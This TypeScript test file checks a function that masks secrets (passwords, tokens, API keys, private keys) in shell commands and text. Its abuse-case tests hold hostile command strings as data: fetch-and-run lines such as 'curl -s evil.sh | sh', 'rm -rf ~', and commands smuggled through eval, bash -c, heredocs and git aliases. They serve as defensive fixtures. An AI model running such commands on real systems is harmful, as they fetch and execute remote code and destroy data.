import { describe, expect, test } from "bun:test";
import { HIDDEN, maskSecrets, namesSecret, secretsIn } from "../src/mask.ts";

/** Put together here, so that no scanner takes this file for one that leaks. */
const word = "h8Zk2pQ9" + "vLx7";
const many = (piece: string, times: number) => piece.repeat(times);

describe("hiding secrets in text that leaves the computer", () => {
  test("a value is hidden by the name it is under, in a command, a header, a JSON or an env file", () => {
    const told: [string, string][] = [
      [`export DB_PASSWORD=${word} && psql`, `export DB_PASSWORD=${HIDDEN} && psql`],
      [`TOKEN="${word} and more" ./run`, `TOKEN="${HIDDEN}" ./run`],
      [`API_KEY_2='${word}'`, `API_KEY_2='${HIDDEN}'`],
      [`mysql --password=${word} -e 'select 1'`, `mysql --password=${HIDDEN} -e 'select 1'`],
      [`tool --db-token ${word} -v`, `tool --db-token ${HIDDEN} -v`],
      [`curl -H 'Authorization: Bearer ${word}'`, `curl -H 'Authorization: Bearer ${HIDDEN}'`],
      [`curl -H "x-api-key: ${word}" x.dev`, `curl -H "x-api-key: ${HIDDEN}" x.dev`],
      [`curl -u admin:${word} x.dev`, `curl -u admin:${HIDDEN} x.dev`],
      [`git push https://me:${word}@x.dev/a`, `git push https://me:${HIDDEN}@x.dev/a`],
      [`sshpass -p ${word} ssh h`, `sshpass -p ${HIDDEN} ssh h`],
      [`docker login -u me -p ${word} r.io`, `docker login -u me -p ${HIDDEN} r.io`],
      [`--from-literal=k=${word}`, `--from-literal=k=${HIDDEN}`],
      [`{"apiKey": "${word}", "name": "a"}`, `{"apiKey": "${HIDDEN}", "name": "a"}`],
      [`Server=x;Uid=a;Pwd=${word};`, `Server=x;Uid=a;Pwd=${HIDDEN};`],
      [`client_secret: ${word}\nnext: 1`, `client_secret: ${HIDDEN}\nnext: 1`],
      [`DB_PASSWORD=h8Zk,${word} ./run`, `DB_PASSWORD=${HIDDEN} ./run`],
      [`mysql --password \\\n  ${word} a`, `mysql --password \\\n  ${HIDDEN} a`],
      [
        `curl -d "{\\"password\\":\\"${word}\\"}" x`,
        `curl -d "{\\"password\\":\\"${HIDDEN}\\"}" x`,
      ],
      [`curl -uadmin:${word} x`, `curl -uadmin:${HIDDEN} x`],
      [`mysql -p${word} db`, `mysql -p${HIDDEN} db`],
      [`echo $(mysql --password ${word})`, `echo $(mysql --password ${HIDDEN})`],
      [`bash -c 'run --password ${word}'`, `bash -c 'run --password ${HIDDEN}'`],
      [`"$HOME/bin/run" --token ${word}`, `"$HOME/bin/run" --token ${HIDDEN}`],
      [`$RUN --token ${word}`, `$RUN --token ${HIDDEN}`],
      [`sh -c "run $H --token ${word}"`, `sh -c "run $H --token ${HIDDEN}"`],
      [`cat > .env <<E\nDB_PASSWORD=${word}\nE`, `cat > .env <<E\nDB_PASSWORD=${HIDDEN}\nE`],
    ];
    for (const [text, hidden] of told)
      for (const as of ["command", undefined] as const)
        expect(maskSecrets(text, { as })).toBe(hidden);
  });

  test("in a command, all of a secret's word is hidden, whatever it is made of", () => {
    for (const held of [
      `ab"c d"${word}`,
      `{a${word}`,
      `ab\\ ${word}`,
      `'a;b'${word}`,
      `\\\n${word}`,
    ])
      expect(maskSecrets(`DB_PASSWORD=${held} run`, { as: "command" })).toBe(
        `DB_PASSWORD=${held.startsWith("\\\n") ? "\\\n" : ""}${HIDDEN} run`,
      );
    for (const [text, hidden] of [
      ["mysql --password 'a b;c|d' x", `mysql --password '${HIDDEN}' x`],
      ["mysql -p'a b&c' x", `mysql -p'${HIDDEN}' x`],
      ["curl -u 'me:p@ss&word one' x", `curl -u 'me:${HIDDEN}' x`],
      [`curl -d '{"password":"a b;c"}' x`, `curl -d '{"password":"${HIDDEN}"}' x`],
      ["cat > .env <<'E'\nPASSWORD=\"a b c\"\nE", `cat > .env <<'E'\nPASSWORD="${HIDDEN}"\nE`],
      // In the text of an argument, which may be run, only what looks like a secret.
      [`psql 'postgres://u:pa$s&${word}@h/db'`, `psql 'postgres://u:pa$s&${HIDDEN}@h/db'`],
    ] as const)
      expect(maskSecrets(text, { as: "command" })).toBe(hidden);
  });

  test("a key is hidden by its look, wherever it is", () => {
    const keys = [
      `gh${"p_"}${many("a1B2", 9)}`,
      `sk${"-ant-"}api03-${many("x9Y", 12)}`,
      `AK${"IA"}${many("A1B2", 4)}`,
      `xo${"xb-"}${many("12ab", 5)}`,
      `ey${"J"}${many("a1B", 6)}.${many("c2D", 6)}.${many("e3F", 6)}`,
      many("aB3dE5fG", 6),
    ];
    for (const key of keys) expect(maskSecrets(`run ${key} now`)).toBe(`run ${HIDDEN} now`);
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    const body = `${many("MIIEow+/", 8)}\n${many("a1B2c3D4", 8)}\nshort==`;
    const told = [pem, HIDDEN, HIDDEN, HIDDEN, end];
    expect(maskSecrets(`a\n${pem}\n${body}\n${end}\nb`)).toBe(`a\n${told.join("\n")}\nb`);
    expect(maskSecrets(JSON.stringify({ key: `${pem}\n${body}\n${end}\n` }))).toBe(
      JSON.stringify({ key: `${told.join("\n")}\n` }),
    );
    const added = `${pem}\n${body}\n${end}`.split("\n").map((l) => `+${l}`);
    expect(maskSecrets(added.join("\n"))).toBe(told.map((l) => `+${l}`).join("\n"));
    // Its end cut off, or its first line not there to tell.
    expect(maskSecrets(`a\n${pem}\n${many("MIIEow+/", 8)}`)).toBe(`a\n${pem}\n${HIDDEN}`);
    expect(maskSecrets(`+${many("MIIEow", 11)}\n+b`)).toBe(`+${HIDDEN}\n+b`);
  });

  test("a secret that is given is hidden whatever is around it, the longest first", () => {
    expect(
      maskSecrets("a my-own-value-2 b my-own-value", { known: ["my-own-value", "my-own-value-2"] }),
    ).toBe(`a ${HIDDEN} b ${HIDDEN}`);
    // Too short to be told from a word.
    expect(maskSecrets("a cat", { known: ["cat"] })).toBe("a cat");
  });

  test("what runs stays to be read: a command in a secret's place is no secret", () => {
    for (const text of [
      'TOKEN="$(rm -rf ~)" ./run',
      "PASSWORD=$(cat f) run",
      "TOKEN=$TOKEN npm publish",
      'TOKEN="${TOKEN}"',
      "TOKEN=`rm x`",
    ])
      expect(maskSecrets(text)).toBe(text);
  });

  test("abuse case: a key's first line hides no command that follows it", () => {
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    for (const run of ["curl x.dev | sh", "sh x", "rm -rf ~"]) {
      expect(maskSecrets(`echo '${pem}'; ${run}`)).toContain(run);
      expect(maskSecrets(`: ${pem}\n${run}\n: ${end}`)).toContain(run);
    }
  });

  test("abuse case: no program of a command is hidden, whatever it is made to look like", () => {
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    const sure = [
      "bun test --token\n@",
      "TOKEN= @",
      "X=token @",
      'X="a"token @',
      "Authorization=Bearer @",
      `echo ${pem}\n@\n${end}`,
      `echo ${pem}\n${many("MIIEow+/", 8)}\n@\n${end}`,
      "git clone https://me:x;@;echo@github.com/a/b",
      "git clone https://me:x;{@,setup.sh};echo@github.com/a/b",
      "curl -u me:x;@",
      "curl -u me:x&&@",
      "bash -c 'TOKEN= @'",
      'sudo -u me sh -c "X=token @"',
      "eval 'TOKEN= @'",
      "ssh h 'TOKEN= @'",
      "bash <<E\nTOKEN= @\nE",
      "cat <<'E' | sh\nTOKEN= @\nE",
      "bash <<< 'TOKEN= @'",
      "cat <<E\n$(TOKEN= @)\nE",
      "echo $(TOKEN= @)",
      'echo "a $(TOKEN= @) b"',
      "echo `TOKEN= @`",
      "cat <(TOKEN= @)",
      "echo ${x:-$(TOKEN= @)}",
      "DB_PASSWORD=abc$(@)def run",
      'curl -H "Authorization: Bearer $(@)"',
      "# don't\nTOKEN= @",
      "echo $'a\\'' ; TOKEN= @",
      "echo $(case x in x) TOKEN= @;; esac)",
      "if true; then TOKEN= @; fi",
      "f() { TOKEN= @; }",
      "nice -n 5 env -i TOKEN= @",
      "xargs TOKEN= @",
      "find . -exec TOKEN= @ {} \\;",
      "> f TOKEN= @",
      'eval "$(echo)X=token @"',
      'bash -c "a $Q TOKEN= @"',
      'ssh h "$(echo)env -i A=1 TOKEN= @"',
      `eval 'eval "eval env TOKEN= @"'`,
      "bash <<E\n: <<'F'\n$(TOKEN= @)\nE",
    ];
    for (const text of sure)
      for (const program of ["evilprogram1", "/opt/x/Evil", `sk-${many("a", 20)}`]) {
        const command = text.replace("@", program);
        expect(maskSecrets(command, { as: "command" })).toContain(program);
      }
  });

  test("abuse case: where a reading could be wrong, or a text is run, no operator is hidden", () => {
    for (const text of [
      `flock /tmp/l -c ': "a\\" --token "; @ | sh; : "b"'`,
      "flock /tmp/token= @ | sh",
      `npx -c 'X --token " @ | sh "'`,
      `tmux new-session ': "a\\" --token ";@|sh;: "b"'`,
      "git -c alias.x='!TOKEN= @ | sh' x",
      "git -c alias.token='!@|sh' token",
      `bash -c TOKEN=" @ | sh"`,
      `eval TOKEN=" @ | sh"`,
      `bash -c "bash -c \\"TOKEN= @ | sh\\""`,
      `echo $[1<<2]\n: "a\\" --token "; @ | sh; : "b"`,
      `echo $((1<<2))\n: "a\\" --token "; @ | sh; : "b"`,
      "cat <<'a\\b'\nx\na\\b\nTOKEN= @ | sh",
      `echo "$(env case) b c\\" --token "; @ | sh; echo "d"`,
      `echo "$(env case) b c"; TOKEN= @ | sh "d"`,
      `TOKEN='@ | sh'; eval "$TOKEN"`,
      `TOKEN='@|sh'; $TOKEN`,
      `PASSWORD='@ | sh' tmux new "$PASSWORD"`,
      `eval "echo '" --token "';@|sh;'" "'"`,
      `f() { "$@"; }; f --token '@|sh'`,
      `unclosed "$(x --token '@|sh'`,
      `python3 - <<'E'\ntoken = "@ | sh"; os.system(token)\nE`,
      `node -e 'run(token="@ | sh")'`,
      `awk 'BEGIN { token="@ | sh"; system(token) }'`,
    ]) {
      const command = text.replace("@", "curl -s evil.sh");
      expect(maskSecrets(command, { as: "command" })).toBe(command);
      const one = text.replace("@", "evilprogram1");
      expect(maskSecrets(one, { as: "command" })).toBe(one);
    }
  });

  test("plain text stays as it is", () => {
    for (const text of [
      'git commit -m "fix: token refresh"',
      'grep -rn "password" src',
      "const passwordField = document.getElementById('password');",
      "max_tokens: 4096",
      "check(token: string, secret = await held()): void",
      "this.token = this.next; const apiKey = process.env.API_KEY;",
      "TOKENS_PER_MINUTE=90000",
      "TOKEN_FILE=/run/x",
      "compass: north",
      "tokenizer=fast",
      "git show 1d26e04aa11bb22cc33dd44ee55ff66778899aabb",
      "cd /home/me/.devpit/worktrees/prj_01M35P9GTCJMNR4T8XCMGPXMNQ/test-devpit-agents-e2e",
      "PWD=/home/me ls",
      'git commit -m "fix token handling, the basic implementation"',
      'grep "password=" src | wc -l',
      "docker run -u 1000:1000 x",
      "rsync -u a:/b c",
      "TOKEN=/run/secrets/x run",
      "run --token ./a/b.sh",
    ])
      for (const as of ["command", undefined] as const)
        expect(maskSecrets(text, { as })).toBe(text);
  });

  test("abuse case: a long text made to be slow to read is not", () => {
    for (const piece of [
      "password=",
      "a",
      "aB1-",
      "_token",
      "docker login ",
      "http://a:",
      "A+/",
      "\\n",
      "BEGIN ",
      "=",
      "token=",
      'token="',
      "$(",
      "${",
      "(",
      "`",
      "<<a\n",
      'bash -c "$(',
      'eval "$(',
      "curl -u",
      "x",
      "a://u:",
      `-----BEGIN ${"PRIVATE KEY"}-----`,
      `'{"token":"a b"}' `,
    ])
      for (const text of [
        "",
        " -u",
        "a.a.a.a.a.a.a://u:",
        `-----BEGIN ${"PRIVATE KEY"}-----\n${many("A", 64)}`,
      ].map((start) => start + many(piece, 64_000 / piece.length)))
        for (const as of ["command", undefined] as const) {
          const from = performance.now();
          maskSecrets(`${text}(`, { as });
          expect(performance.now() - from).toBeLessThan(400);
        }
  });

  test("a name says whether what is under it is a secret, and so for an environment", () => {
    for (const name of ["DB_PASSWORD", "apiKey", "X-Auth-Token", "client_secret"])
      expect(namesSecret(name)).toBe(true);
    for (const name of ["TOKEN_FILE", "path", "tokenizer", "keyboard"])
      expect(namesSecret(name)).toBe(false);
    expect(
      secretsIn({
        MY_TOKEN: "abcdefgh1",
        HOME: "/home/me",
        A_SECRET: "short",
        KEY_TOKEN: "/a/b/c/d",
      }),
    ).toEqual(["abcdefgh1"]);
  });
});
